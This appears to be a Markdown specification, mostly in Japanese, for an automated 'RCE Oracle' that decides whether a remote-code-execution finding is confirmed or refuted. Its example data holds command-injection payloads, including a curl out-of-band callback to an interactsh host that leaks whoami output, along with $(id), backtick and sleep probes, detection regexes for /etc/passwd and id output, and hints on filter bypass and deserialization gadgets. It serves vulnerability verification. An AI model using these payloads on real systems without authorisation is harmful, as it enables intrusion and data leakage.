---
type: rce
severity_cap: critical
description: Remote Code Execution の機械的判定基準
---

# RCE Oracle

## 前提データ

```json
{
  "interactsh_session": "nzrce7x2.interactsh.com",
  "canary_token": "nzrce7x2",
  "baseline": {
    "request": {"method": "POST", "url": "/render", "body": {"input": "hello"}},
    "response": {"status": 200, "timing_ms": 180}
  },
  "oob_probe": {
    "payload": "; curl nzrce7x2.interactsh.com/$(whoami) ;",
    "response": {"status": 200},
    "callbacks_received": [
      {"type": "HTTP", "path": "/root", "source_ip": "<TARGET_IP>", "delta_s": 0.8}
    ]
  },
  "output_probe": {
    "payload": "$(id)",
    "response": {"body": "Hello uid=0(root) gid=0(root) groups=0(root)"}
  },
  "timing_probe": {
    "payload": "; sleep 5 ;",
    "response": {"timing_ms": 5200}
  },
  "backticks_probe": {
    "payload": "`id`",
    "response": {"body": "Hello uid=0(root)..."}
  }
}
```

## required_signals (OR: いずれか 1 つで confirmed)

### signal-a: oob_with_command_output
- **evaluator**: `oob_callback`
- **criterion**:
  - `callbacks_received >= 1`
  - AND callback `path` contains `/root` or `/<known_user>` (= `whoami` 出力が path に含まれている = コマンド実行成立)
  - AND `delta_s < 60`
- **false_positive_guards**:
  - source_ip が target に属する
  - baseline では callback なし
  - 3 回 retry で少なくとも 2 回受信

### signal-b: command_output_in_response
- **evaluator**: `body_grep`
- **criterion**: response.body に以下のいずれか:
  - `/uid=\d+\(.+\)\s+gid=\d+/` (id コマンドの出力)
  - `/Linux [\w.-]+ \d+\.\d+\.\d+/` (uname -a)
  - `/^total \d+\n[d-].{9}/m` (ls -la 出力)
  - `/root:x:0:0:/m` (cat /etc/passwd 出力)
- **false_positive_guards**:
  - baseline.response.body にこれらのパターンが含まれない
  - ランダム canary を含めたコマンド (`echo nzrce7x2`) が body に reflect されること

### signal-c: timing_based_blind_rce
- **evaluator**: `timing_delta`
- **criterion**:
  - `timing_probe.timing_ms - baseline.timing_ms >= 4500`
  - AND `timing_probe.timing_ms - baseline.timing_ms <= 7000`
- **false_positive_guards**: 3 回実行して 3 回とも delta 4500ms 以上

### signal-d: filesystem_side_effect
- **evaluator**: 後続 request
- **criterion**: `touch /tmp/canary_<token>` 後、`cat /tmp/canary_<token>` or別 endpoint経由で存在確認成功

## refutation_signals

### signal-r1: sanitized_output
- **evaluator**: `body_grep`
- **criterion**: payload が escape されて literal として出力 (例: `; curl nzrce7x2.interactsh.com ;` がそのまま response に表示されるだけで実行されていない)

### signal-r2: sandboxed_runtime
- **evaluator**: `body_grep`
- **criterion**: response に `sandbox|permission denied|command not found|seccomp` 等のシグナル AND 3 つの異なる payload 全てで同様

### signal-r3: no_oob_no_timing_no_output
- **evaluator**: 複合
- **criterion**: 3 つの probe 全てで no signal (oob なし + timing 差なし + body に output なし)

## inconclusive_signals

### signal-i1: partial_filter_bypass
- **criterion**: `;` は block されるが `|`, `&&`, backticks は通る可能性
- **推奨 refine**: 別 separator で試行

### signal-i2: argument_injection
- **criterion**: shell metacharacter は block だが argument として挿入可能 (例: `--exec=...`)
- **推奨 refine**: CLI tool 固有のフラグ悪用

### signal-i3: deserialization_path
- **criterion**: input が pickle/yaml/java serialized object として解釈される場合
- **推奨 refine**: deserialization payload (ysoserial, pickle gadget chain)

## PoC 生成ヒント

- interactsh session ID (再発行して PoC 実行時に fresh な callback)
- 3 段階の escalation: blind OOB → output leak → filesystem mod
- クリーンアップ (touch した canary ファイルを rm) を PoC に含める
- `whoami` 出力のハッシュや path fragment を証拠として記載
